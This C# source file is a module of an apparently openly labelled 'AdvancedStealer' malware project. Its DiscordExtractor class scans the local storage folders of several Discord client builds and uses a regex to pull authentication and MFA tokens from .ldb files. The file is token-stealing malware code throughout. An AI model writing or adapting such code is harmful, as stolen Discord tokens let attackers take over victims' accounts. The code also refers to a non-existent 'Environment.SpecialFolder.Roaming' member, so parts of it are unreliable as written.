using System;
using System.Collections.Generic;
using System.IO;
using System.Text.RegularExpressions;
using System.Text;

namespace AdvancedStealer.Modules
{
    public class DiscordExtractor
    {
        public List<string> ExtractTokens()
        {
            List<string> tokens = new List<string>();
            string[] paths = {
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), @"Discord\Chrome\Local Storage\leveldb"),
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Roaming), @"Discord\Local Storage\leveldb"),
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), @"discordcanary\Chrome\Local Storage\leveldb"),
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Roaming), @"discordcanary\Local Storage\leveldb"),
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.LocalApplicationData), @"discordptb\Chrome\Local Storage\leveldb"),
                Path.Combine(Environment.GetFolderPath(Environment.SpecialFolder.Roaming), @"discordptb\Local Storage\leveldb")
            };

            foreach (var path in paths)
            {
                if (!Directory.Exists(path)) continue;

                foreach (var file in Directory.GetFiles(path, "*.ldb"))
                {
                    try
                    {
                        string content = File.ReadAllText(file);
                        // Regex para tokens do Discord (padrão atualizado)
                        var matches = Regex.Matches(content, @"[\w-]{24}\.[\w-]{6}\.[\w-]{27}|mfa\.[\w-]{84}");
                        foreach (Match match in matches)
                        {
                            if (!tokens.Contains(match.Value)) tokens.Add(match.Value);
                        }
                    }
                    catch { }
                }
            }
            return tokens;
        }
    }
}
